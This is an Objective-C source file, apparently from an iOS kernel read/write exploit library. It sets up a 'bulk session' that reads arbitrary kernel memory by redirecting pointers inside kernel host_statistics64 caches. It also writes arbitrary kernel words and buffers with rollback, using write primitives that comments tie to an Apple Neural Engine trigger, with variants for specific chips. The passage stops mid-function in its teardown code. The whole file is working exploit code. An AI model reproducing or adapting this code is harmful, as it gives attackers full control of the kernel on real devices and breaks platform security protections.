#import "krw_internal.h"

#import <mach/mach.h>
#import <mach/mach_host.h>
#import <mach/mach_time.h>
#import <string.h>
#import <unistd.h>

static NSString *const KRWBulkErrorDomain = @"com.0xjohnny.krw";
static const uint64_t kBulkPageSize = 0x4000ULL;
static const NSUInteger kBulkPrimeCalls = 16;
static const NSUInteger kBulkWindowLimit = 262144;
static const NSUInteger kBulkPollLimit = 524288;
static const uint64_t kBulkSessionLimitMilliseconds =
    30ULL * 60ULL * 1000ULL;
#if !KRW_SETUP_ONLY
static const size_t kObservedWriteBufferLimit = 1U << 20;
#endif

_Static_assert(HOST_VM_INFO64_COUNT == 0x68,
               "24B156 HOST_VM_INFO64 count changed");

static BOOL BulkUsesComposedExactWrite(const KRWTarget *target) {
    return target && target->transientZeroWrite;
}

static uint64_t BulkElapsedMilliseconds(uint64_t startTicks) {
    if (!startTicks) return 0;
    static mach_timebase_info_data_t timebase;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        mach_timebase_info(&timebase);
    });
    uint64_t elapsedTicks = mach_absolute_time() - startTicks;
    __uint128_t nanoseconds = (__uint128_t)elapsedTicks * timebase.numer /
        timebase.denom;
    return (uint64_t)(nanoseconds / 1000000ULL);
}

// Each poll reuses caller-provided storage and does not allocate. Repeated ANE
// model creation can damage the app heap while the trigger is active, so an
// NSData creation at this point can abort the process. The caller owns `out`,
// which holds exactly `expectedCount` 32-bit words for one kernel copyout.
static kern_return_t BulkHostStatisticsFill(
    host_flavor_t flavor, mach_msg_type_number_t expectedCount,
    NSUInteger calls, uint32_t *out,
    mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > HOST_VM_INFO64_COUNT) {
        return KERN_FAILURE;
    }
    if (calls == 0) calls = 1;
    kern_return_t result = KERN_FAILURE;
    mach_msg_type_number_t count = 0;
    for (NSUInteger index = 0; index < calls; ++index) {
        memset(out, 0, (size_t)expectedCount * sizeof(uint32_t));
        count = expectedCount;
        result = host_statistics64(mach_host_self(), flavor,
                                   (host_info64_t)out, &count);
        if (result != KERN_SUCCESS || count != expectedCount) break;
    }
    if (lastCount) *lastCount = count;
    return result;
}

static NSData *BulkHostStatisticsCacheCopy(
    host_flavor_t flavor, mach_msg_type_number_t expectedCount,
    NSUInteger calls, kern_return_t *lastReturn,
    mach_msg_type_number_t *lastCount) {
    if (expectedCount == 0 || expectedCount > HOST_VM_INFO64_COUNT) return nil;
    uint32_t words[HOST_VM_INFO64_COUNT] = {0};
    mach_msg_type_number_t count = 0;
    kern_return_t result = BulkHostStatisticsFill(
        flavor, expectedCount, calls, words, &count);
    if (lastReturn) *lastReturn = result;
    if (lastCount) *lastCount = count;
    if (result != KERN_SUCCESS || count != expectedCount) return nil;
    return [NSData dataWithBytes:words
                         length:(NSUInteger)expectedCount * sizeof(uint32_t)];
}

@interface KRWContext (BulkSessionPrivate)
- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error;
#if !KRW_SETUP_ONLY
- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error;
#endif
- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         error:(NSError **)error;
- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error;
- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             error:(NSError **)error;
#if !KRW_SETUP_ONLY
- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       error:(NSError **)error;
#endif
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result;
- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error;
@end

static BOOL KRWBulkRead(KRWContext *context, uint64_t address,
                        void *output, size_t size, NSError **error) {
    return [context bulkReadAtAddress:address output:output size:size
                                error:error];
}

static BOOL KRWSessionWrite(KRWContext *context, uint64_t address,
                            const void *input, size_t size, NSError **error) {
#if KRW_SETUP_ONLY
    return [context aneWriteAtAddress:address input:input size:size
                                error:error];
#else
    return [context observedWriteBufferAtAddress:address input:input size:size
                                           error:error];
#endif
}

@implementation KRWContext (BulkSession)

#pragma mark - Acknowledged bulk cache session

- (BOOL)isBulkReadSessionActive {
    return _bulk.active;
}

- (BOOL)beginBulkReadSessionWithError:(NSError **)error {
    if (_bulk.active) {
        return [self fail:@"a bulk kernel read session is already open"
                         code:84 error:error];
    }
    if (!self.ready) {
        return [self fail:@"bulk session requires initialized kernel I/O"
                         code:84 error:error];
    }

    uint64_t control = 0;
    uint64_t originalData = 0;
    uint64_t ackControl = 0;
    uint64_t ackOriginalData = 0;
    uint64_t primaryPointerField = 0;
    uint64_t imageEnd = 0;
    uint64_t originalEnd = 0;
    uint64_t ackOriginalEnd = 0;
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    const size_t ackWindowSize =
        (size_t)_target.bulkReadAckCount * sizeof(uint32_t);
    if (_target.bulkReadControlBase == 0 ||
        _target.bulkReadDataBase == 0 ||
        _target.bulkReadFlavor == 0 ||
        _target.bulkReadCount == 0 ||
        _target.bulkReadAckControlBase == 0 ||
        _target.bulkReadAckDataBase == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0 ||
        _target.bulkReadCount > HOST_VM_INFO64_COUNT ||
        _target.bulkReadAckCount > HOST_VM_INFO64_COUNT ||
        windowSize != 16 || ackWindowSize < sizeof(uint64_t) ||
        ackWindowSize > kBulkPageSize ||
        __builtin_add_overflow(_target.bulkReadControlBase,
                               self.slide, &control) ||
        __builtin_add_overflow(_target.bulkReadDataBase,
                               self.slide, &originalData) ||
        __builtin_add_overflow(_target.bulkReadAckControlBase,
                               self.slide, &ackControl) ||
        __builtin_add_overflow(_target.bulkReadAckDataBase,
                               self.slide, &ackOriginalData) ||
        __builtin_add_overflow(control, 0x18ULL, &primaryPointerField) ||
        __builtin_add_overflow(self.runtimeKernelBase, _target.imageSize,
                               &imageEnd) ||
        __builtin_add_overflow(originalData, windowSize, &originalEnd) ||
        __builtin_add_overflow(ackOriginalData, ackWindowSize,
                               &ackOriginalEnd) ||
        control < self.runtimeKernelBase || control + 0x28 > imageEnd ||
        originalData < self.runtimeKernelBase || originalEnd > imageEnd ||
        ackControl < self.runtimeKernelBase || ackControl + 0x28 > imageEnd ||
        ackOriginalData < self.runtimeKernelBase || ackOriginalEnd > imageEnd ||
        ackControl == control || ackOriginalData == originalData ||
        primaryPointerField < self.runtimeKernelBase ||
        primaryPointerField + ackWindowSize > imageEnd) {
        return [self fail:@"bulk cache address invariant failed"
                         code:84 error:error];
    }

    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *prime = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount,
        kBulkPrimeCalls, &hostReturn, &hostCount);
    if (!prime || prime.length != windowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }
    NSData *ackPrime = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount,
        kBulkPrimeCalls, &hostReturn, &hostCount);
    if (!ackPrime || ackPrime.length != ackWindowSize) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache prime failed kr=0x%x count=%u",
            hostReturn, hostCount] code:84 error:error];
    }

    // Publish cleanup state before either record is frozen. A carrier error
    // can still leave its mapped store visible, so teardown must be able to
    // restore a partially configured session.
    memset(&_bulk, 0, sizeof(_bulk));
    _bulk.active = YES;
    _bulk.control = control;
    _bulk.originalData = originalData;
    _bulk.currentData = originalData;
    _bulk.pointerUncertain = NO;
    _bulk.ackControl = ackControl;
    _bulk.ackOriginalData = ackOriginalData;
    _bulk.ackCurrentData = ackOriginalData;
    _bulk.ackPointerUncertain = NO;
    _bulk.ackReady = NO;
    _bulk.windowCount = 0;
    _bulk.pointerPollCount = 0;
    _bulk.valuePollCount = 0;
    _bulk.startTicks = mach_absolute_time();

    NSError *ackError = nil;
    BOOL freezeAckLast = [self write64MaxAtAddress:ackControl
                                             value:UINT64_MAX
                                             error:&ackError];
    BOOL freezeAckCurrent = freezeAckLast &&
        [self write64MaxAtAddress:ackControl + 8 value:0x100
                            error:&ackError];
    NSData *ackFrozen = freezeAckCurrent ? BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount) : nil;
    if (!ackFrozen || ackFrozen.length != ackWindowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache freeze failed: %@; "
             "kr=0x%x count=%u cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown", hostReturn,
            hostCount, cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    _bulk.ackPointerUncertain = YES;
    KRWModelLoadResult *ackZeroResult = nil;
    KRWModelLoadResult *ackMaxResult = nil;
    BOOL redirected = NO;
    if (BulkUsesComposedExactWrite(&_target) && _target.zeroMapCount == 1) {
        // H12's carrier returns only after both stores are visible, so its
        // successful zero load can be released as soon as the cache confirms
        // the final pointer.
        redirected = [self composedWrite64AtAddress:ackControl + 0x18
                                               value:primaryPointerField
                                      zeroLoadResult:&ackZeroResult
                                       maxLoadResult:&ackMaxResult
                                               error:&ackError];
    } else {
        // H18 must retain its bounded settle here: this cache cannot safely
        // observe its own temporarily zero pointer. iPad uses direct exact.
        redirected = [self write64ExactAtAddress:ackControl + 0x18
                                      value:primaryPointerField
                                      error:&ackError];
    }
    uint64_t observedPointer = 0;
    if (redirected) {
        _bulk.ackCurrentData = primaryPointerField;
        _bulk.ackPointerUncertain = NO;
        redirected = [self copyBulkReadAcknowledgedPointer:&observedPointer
                                                     error:&ackError];
        if (redirected && observedPointer != originalData) {
            // A previously interrupted session (or a different kernel state)
            // can leave the primary cache pointed somewhere other than the
            // target's data base.  Adopt the observed pointer as this
            // session's baseline: every read retargets it before a copyout
            // and teardown restores this observed value, so nothing depends
            // on the target value matching the live kernel state.
            uint64_t observedEnd = 0;
            BOOL adoptable =
                KRWIsCanonicalKernelAddress(observedPointer) &&
                !__builtin_add_overflow(observedPointer,
                                        (uint64_t)windowSize - 1,
                                        &observedEnd) &&
                KRWIsCanonicalKernelAddress(observedEnd);
            if (adoptable) {
                originalData = observedPointer;
                _bulk.originalData = originalData;
                _bulk.currentData = originalData;
            } else {
                redirected = NO;
                ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                    userInfo:@{NSLocalizedDescriptionKey:
                        [NSString stringWithFormat:
                            @"acknowledgement cache observed %@ instead of %@",
                            KRWHex64(observedPointer), KRWHex64(originalData)]}];
            }
        }
        if (!redirected && !ackError) {
            ackError = [NSError errorWithDomain:KRWBulkErrorDomain code:84
                userInfo:@{NSLocalizedDescriptionKey:
                    [NSString stringWithFormat:
                        @"acknowledgement cache observed %@ instead of %@",
                        KRWHex64(observedPointer), KRWHex64(originalData)]}];
        }
    }
    if (!redirected) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement-cache redirect failed: %@; cleanup=%@%@",
            ackError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    [self releaseObservedLoadResult:ackZeroResult];
    [self releaseObservedLoadResult:ackMaxResult];
    _bulk.ackReady = YES;

    NSError *freezeError = nil;
    BOOL freezeLast = [self write64MaxAtAddress:control
                                          value:UINT64_MAX
                                          error:&freezeError];
    BOOL freezeCurrent = freezeLast &&
        [self write64MaxAtAddress:control + 8 value:0x100
                            error:&freezeError];
    if (!freezeCurrent) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk primary-cache freeze failed: %@; cleanup=%@%@",
            freezeError.localizedDescription ?: @"unknown",
            cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }
    NSData *frozen = BulkHostStatisticsCacheCopy(
        _target.bulkReadFlavor, _target.bulkReadCount, 1,
        &hostReturn, &hostCount);
    if (!frozen || frozen.length != windowSize) {
        NSError *cleanupError = nil;
        BOOL cleaned = [self endBulkReadSessionWithError:&cleanupError];
        return [self fail:[NSString stringWithFormat:
            @"bulk frozen-cache check failed kr=0x%x count=%u; cleanup=%@%@",
            hostReturn, hostCount, cleaned ? @"succeeded" : @"failed",
            cleanupError ? [NSString stringWithFormat:@" (%@)",
                cleanupError.localizedDescription] : @""]
                         code:84 error:error];
    }

    // Socket setup and the demo share this temporary ANE read implementation.
    // Switch the complete function pair once. Session teardown restores the
    // carrier that initialization selected, including an active socket.
    _primitives = (KRWPrimitivePair){
        .read = KRWBulkRead,
        .write = KRWSessionWrite,
    };
    return YES;
}

- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error {
    if (!_bulk.active || _bulk.ackControl == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0) {
        return [self fail:@"bulk acknowledgement requested without a cache"
                         code:85 error:error];
    }
    if (_bulk.pointerPollCount >= kBulkPollLimit) {
        return [self fail:@"bulk acknowledgement poll limit reached"
                         code:85 error:error];
    }
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *snapshot = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    ++_bulk.pointerPollCount;
    if (!snapshot || snapshot.length < sizeof(uint64_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement copy failed kr=0x%x count=%u",
            hostReturn, hostCount] code:85 error:error];
    }
    uint64_t observed = 0;
    memcpy(&observed, snapshot.bytes, sizeof(observed));
    if (value) *value = observed;
    return YES;
}

- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             error:(NSError **)error {
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    while (BulkElapsedMilliseconds(start) <= 1500) {
        NSError *pollError = nil;
        if (![self copyBulkReadAcknowledgedPointer:&observed
                                             error:&pollError]) {
            return [self fail:[NSString stringWithFormat:
                @"bulk pointer acknowledgement failed: %@",
                pollError.localizedDescription ?: @"unknown"]
                             code:85 error:error];
        }
        if (observed == value) return YES;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"bulk pointer acknowledgement timed out wanted=%@ observed=%@",
        KRWHex64(value), KRWHex64(observed)] code:85 error:error];
}

- (void)releaseObservedLoadResult:(KRWModelLoadResult *)result {
    if (!result || result.programHandle == 0) return;
    // Every result already owns a delayed unload. Queue an immediate unload
    // after the mapped store is visible. If this request fails, the delayed
    // unload remains responsible for releasing the model.
    [_transport acknowledgeObservedLoadResult:result error:nil];
}

- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"bulk pointer update without an acknowledged session"
                         code:85 error:error];
    }
    if (!_bulk.pointerUncertain && _bulk.currentData == value) {
        return YES;
    }

    const uint64_t previous = _bulk.currentData;
    const BOOL monotonic = !forceExact && !_bulk.pointerUncertain &&
        value > previous;
    _bulk.pointerUncertain = YES;
    BOOL issued = NO;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    if (monotonic) {
        issued = [self write64MaxAtAddress:_bulk.control + 0x18
                                     value:value loadResult:&maxResult
                                     error:error];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        // The acknowledgement cache treats the pointer field as data, so it
        // safely observes the zero+max pair without dereferencing the zero.
        issued = [self composedWrite64AtAddress:_bulk.control + 0x18
                                           value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:error];
    } else {
        issued = [self write64ExactAtAddress:_bulk.control + 0x18
                                  value:value error:error];
    }
    if (!issued) return NO;

    if (![self waitForBulkReadDataPointer:value error:error]) {
        return NO;
    }
    [self releaseObservedLoadResult:zeroResult];
    [self releaseObservedLoadResult:maxResult];
    _bulk.currentData = value;
    _bulk.pointerUncertain = NO;
    return YES;
}

- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error {
    if (!_bulk.active) {
        return [self fail:@"bulk read requested without an open session"
                         code:85 error:error];
    }
    if (size == 0) return YES;
    if (!output || !KRWIsCanonicalKernelAddress(address)) {
        return [self fail:@"bulk read received an invalid kernel range"
                         code:85 error:error];
    }
    uint64_t requestedEnd = 0;
    if (__builtin_add_overflow(address, (uint64_t)size - 1,
                               &requestedEnd) ||
        !KRWIsCanonicalKernelAddress(requestedEnd)) {
        return [self fail:@"bulk read kernel range overflow"
                         code:85 error:error];
    }
    if (BulkElapsedMilliseconds(_bulk.startTicks) >
        kBulkSessionLimitMilliseconds) {
        return [self fail:@"bulk session exceeded its 30 minute bound"
                         code:85 error:error];
    }

    uint8_t *destination = output;
    uint64_t cursor = address;
    size_t remaining = size;
    const uint64_t pageMask = kBulkPageSize - 1;
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    while (remaining != 0) {
        if (_bulk.windowCount >= kBulkWindowLimit) {
            return [self fail:@"bulk session window limit reached"
                             code:85 error:error];
        }
        uint64_t pageOffset = cursor & pageMask;
        size_t pageRemaining = (size_t)(kBulkPageSize - pageOffset);
        size_t amount = MIN(remaining, pageRemaining);
        amount = MIN(amount, windowSize);

        // The 16-byte flavor-3 record matches one allocator tag granule.
        // Align every copyout so the kernel memcpy cannot cross into a
        // differently tagged neighboring allocation.
        uint64_t windowStart = cursor & ~((uint64_t)windowSize - 1);
        size_t sourceOffset = (size_t)(cursor - windowStart);
        amount = MIN(amount, windowSize - sourceOffset);
        if (_bulk.currentData != windowStart &&
            ![self setBulkReadDataPointer:windowStart forceExact:NO
                                    error:error]) {
            return NO;
        }

        uint32_t words[HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = BulkHostStatisticsFill(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            words, &hostCount);
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _target.bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"bulk copyout %@ failed kr=0x%x count=%u",
                KRWHex64(windowStart), hostReturn, hostCount]
                             code:85 error:error];
        }
        memcpy(destination, (const uint8_t *)words + sourceOffset, amount);
        ++_bulk.windowCount;
        destination += amount;
        cursor += amount;
        remaining -= amount;
    }
    return YES;
}

#if !KRW_SETUP_ONLY

- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    const size_t windowSize =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    uint64_t addressEnd = 0;
    uint64_t windowEnd = 0;
    if (__builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        __builtin_add_overflow(_bulk.currentData, windowSize, &windowEnd) ||
        address < _bulk.currentData || addressEnd > windowEnd) {
        return [self fail:@"observed target is outside the current cache window"
                         code:87 error:error];
    }

    const size_t sourceOffset = (size_t)(address - _bulk.currentData);
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    while (BulkElapsedMilliseconds(start) <= 1500) {
        if (_bulk.valuePollCount >= kBulkPollLimit) {
            return [self fail:@"observed write poll limit reached"
                             code:87 error:error];
        }
        uint32_t words[HOST_VM_INFO64_COUNT] = {0};
        mach_msg_type_number_t hostCount = 0;
        kern_return_t hostReturn = BulkHostStatisticsFill(
            _target.bulkReadFlavor, _target.bulkReadCount, 1,
            words, &hostCount);
        ++_bulk.valuePollCount;
        if (hostReturn != KERN_SUCCESS ||
            hostCount != _target.bulkReadCount) {
            return [self fail:[NSString stringWithFormat:
                @"observed write copy failed kr=0x%x count=%u",
                hostReturn, hostCount] code:87 error:error];
        }
        memcpy(&observed, (const uint8_t *)words + sourceOffset,
               sizeof(observed));
        if (observed == value) return YES;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write timed out address=%@ wanted=%@ observed=%@",
        KRWHex64(address), KRWHex64(value), KRWHex64(observed)] code:87 error:error];
}

- (BOOL)observedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                           error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed write requires an acknowledged bulk session"
                         code:87 error:error];
    }
    uint64_t addressEnd = 0;
    if ((address & 7) != 0 || !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, sizeof(uint64_t), &addressEnd) ||
        !KRWIsCanonicalKernelAddress(addressEnd - 1)) {
        return [self fail:@"observed write requires a canonical aligned 8-byte word"
                         code:87 error:error];
    }

    const size_t primaryWindow =
        (size_t)_target.bulkReadCount * sizeof(uint32_t);
    const size_t ackWindow =
        (size_t)_target.bulkReadAckCount * sizeof(uint32_t);
    const struct {
        uint64_t start;
        size_t size;
    } protectedRanges[] = {
        {_bulk.control, 0x28},
        {_bulk.ackControl, 0x28},
        {_bulk.originalData, primaryWindow},
        {_bulk.ackOriginalData, ackWindow},
    };
    for (NSUInteger i = 0;
         i < sizeof(protectedRanges) / sizeof(protectedRanges[0]); ++i) {
        uint64_t protectedEnd = 0;
        if (protectedRanges[i].start != 0 &&
            !__builtin_add_overflow(protectedRanges[i].start,
                                    protectedRanges[i].size,
                                    &protectedEnd) &&
            address < protectedEnd && addressEnd > protectedRanges[i].start) {
            return [self fail:@"observed target overlaps bulk-session state"
                             code:87 error:error];
        }
    }

    uint64_t baseline = 0;
    if (![self bulkReadAtAddress:address output:&baseline
                            size:sizeof(baseline) error:error]) {
        return NO;
    }
    if (baseline == value) return YES;

    NSError *writeError = nil;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    BOOL issued = NO;
    const BOOL h12DirectZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && value == 0;
    if (h12DirectZero) {
        // H12's native zero carrier can publish parser residue after the
        // zero store. Its sealed direct writer has a dedicated exact-zero
        // route, so retain that route for a requested final zero.
        issued = [self write64ExactAtAddress:address value:value
                                  error:&writeError];
    } else if (value == UINT64_MAX) {
        issued = [self write64MaxAtAddress:address value:value
                                 loadResult:&maxResult error:&writeError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        issued = [self composedWrite64AtAddress:address value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:&writeError];
    } else {
        issued = [self write64ExactAtAddress:address value:value
                                  error:&writeError];
    }
    BOOL verified = issued &&
        [self waitForBulkReadValue:value atAddress:address
                            error:&writeError];
    if (verified) {
        [self releaseObservedLoadResult:zeroResult];
        [self releaseObservedLoadResult:maxResult];
        return YES;
    }

    // A rejected or early-returning carrier can still publish a store. Put
    // the exact value observed on entry back and prove the rollback.
    NSError *rollbackError = nil;
    KRWModelLoadResult *rollbackZero = nil;
    KRWModelLoadResult *rollbackMax = nil;
    BOOL rollbackIssued = NO;
    const BOOL h12RollbackZero = _target.hwxCPUSubtype == 3 &&
        _target.zeroMapCount == 1 && baseline == 0;
    if (h12RollbackZero) {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    } else if (baseline == UINT64_MAX) {
        rollbackIssued = [self write64MaxAtAddress:address value:baseline
                                         loadResult:&rollbackMax
                                              error:&rollbackError];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        rollbackIssued = [self composedWrite64AtAddress:address
                                                   value:baseline
                                          zeroLoadResult:&rollbackZero
                                           maxLoadResult:&rollbackMax
                                                   error:&rollbackError];
    } else {
        rollbackIssued = [self write64ExactAtAddress:address value:baseline
                                          error:&rollbackError];
    }
    BOOL rollbackVerified = rollbackIssued &&
        [self waitForBulkReadValue:baseline atAddress:address
                            error:&rollbackError];
    if (rollbackVerified) {
        [self releaseObservedLoadResult:rollbackZero];
        [self releaseObservedLoadResult:rollbackMax];
    }
    return [self fail:[NSString stringWithFormat:
        @"observed write failed: %@; rollback=%@%@",
        writeError.localizedDescription ?: @"carrier or verification failure",
        rollbackVerified ? @"succeeded" : @"failed",
        rollbackError ? [NSString stringWithFormat:@" (%@)",
            rollbackError.localizedDescription] : @""]
                     code:87 error:error];
}

- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error {
    if (size == 0) return YES;
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"observed buffer write requires an acknowledged session"
                         code:89 error:error];
    }
    uint64_t last = 0;
    if (!input || size > kObservedWriteBufferLimit ||
        !KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &last) ||
        !KRWIsCanonicalKernelAddress(last)) {
        return [self fail:@"observed buffer write has an invalid range"
                         code:89 error:error];
    }

    uint64_t shadowStart = address & ~7ULL;
    uint64_t shadowLast = last & ~7ULL;
    uint64_t wordCount64 = ((shadowLast - shadowStart) >> 3) + 1;
    if (wordCount64 > NSUIntegerMax / sizeof(uint64_t)) {
        return [self fail:@"observed buffer write shadow is too large"
                         code:89 error:error];
    }
    NSUInteger wordCount = (NSUInteger)wordCount64;
    NSUInteger shadowLength = wordCount * sizeof(uint64_t);
    if (wordCount > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer snapshot exceeds session budget"
                         code:89 error:error];
    }

    NSMutableData *original = [NSMutableData dataWithLength:shadowLength];
    NSMutableData *desired = [NSMutableData dataWithLength:shadowLength];
    if (![self bulkReadAtAddress:shadowStart output:original.mutableBytes
                            size:shadowLength error:error]) {
        return NO;
    }
    [desired setData:original];
    NSUInteger payloadOffset = (NSUInteger)(address - shadowStart);
    memcpy((uint8_t *)desired.mutableBytes + payloadOffset, input, size);

    const uint64_t *originalWords = original.bytes;
    const uint64_t *desiredWords = desired.bytes;
    NSUInteger changedCount = 0;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] != desiredWords[index]) ++changedCount;
    }
    NSUInteger reserve = 0;
    if (__builtin_mul_overflow(changedCount, (NSUInteger)2, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        __builtin_add_overflow(reserve, wordCount, &reserve) ||
        reserve > kBulkWindowLimit - _bulk.windowCount) {
        return [self fail:@"observed buffer verification exceeds session budget"
                         code:89 error:error];
    }

    NSMutableIndexSet *attempted = [NSMutableIndexSet indexSet];
    NSError *operationError = nil;
    BOOL operationOK = YES;
    for (NSUInteger index = 0; index < wordCount; ++index) {
        if (originalWords[index] == desiredWords[index]) continue;
        [attempted addIndex:index];
        uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
        if (![self observedWrite64AtAddress:wordAddress
                                      value:desiredWords[index]
                                      error:&operationError]) {
            operationOK = NO;
            break;
        }
    }

    NSMutableData *verification = nil;
    if (operationOK) {
        verification = [NSMutableData dataWithLength:shadowLength];
        operationOK = [self bulkReadAtAddress:shadowStart
                                       output:verification.mutableBytes
                                         size:shadowLength
                                        error:&operationError] &&
            [verification isEqualToData:desired];
        if (!operationOK && !operationError) {
            operationError = [NSError errorWithDomain:KRWBulkErrorDomain code:89
                userInfo:@{NSLocalizedDescriptionKey:
                    @"observed buffer verification mismatch"}];
        }
    }

    if (!operationOK) {
        NSError *rollbackError = nil;
        BOOL rolledBack = YES;
        NSUInteger index = attempted.lastIndex;
        while (index != NSNotFound) {
            uint64_t wordAddress = shadowStart + index * sizeof(uint64_t);
            NSError *oneError = nil;
            if (![self observedWrite64AtAddress:wordAddress
                                          value:originalWords[index]
                                          error:&oneError]) {
                rolledBack = NO;
                if (!rollbackError) rollbackError = oneError;
            }
            index = [attempted indexLessThanIndex:index];
        }
        NSMutableData *rolledBackBytes =
            [NSMutableData dataWithLength:shadowLength];
        BOOL rollbackRead = [self bulkReadAtAddress:shadowStart
                                             output:rolledBackBytes.mutableBytes
                                               size:shadowLength
                                              error:&rollbackError];
        rolledBack = rolledBack && rollbackRead &&
            [rolledBackBytes isEqualToData:original];
        return [self fail:[NSString stringWithFormat:
            @"observed buffer write failed (%@); rollback=%@%@",
            operationError.localizedDescription ?: @"unknown",
            rolledBack ? @"succeeded" : @"failed",
            rollbackError ? [NSString stringWithFormat:@" (%@)",
                rollbackError.localizedDescription] : @""]
                         code:89 error:error];
    }

    return YES;
}

#endif

#pragma mark - Bulk session teardown

- (BOOL)endBulkReadSessionWithError:(NSError **)error {
    if (!_bulk.active) return YES;

    if (!_bulk.ackReady) {
        // A begin that failed before the acknowledgement cache was ready
        // leaves the session half configured, and the ordered restore path
        // below cannot run without an acknowledged session.  Restore the
        // primary data pointer directly and drop the session so every later
        // read falls back to the sealed path instead of failing forever.
        NSError *directError = nil;
        BOOL directRestore = NO;
        if (BulkUsesComposedExactWrite(&_target) && _target.zeroMapCount == 1) {
            directRestore = [self composedWrite64AtAddress:
                _bulk.control + 0x18
                                                   value:_bulk.originalData
                                                   error:&directError];
        } else {
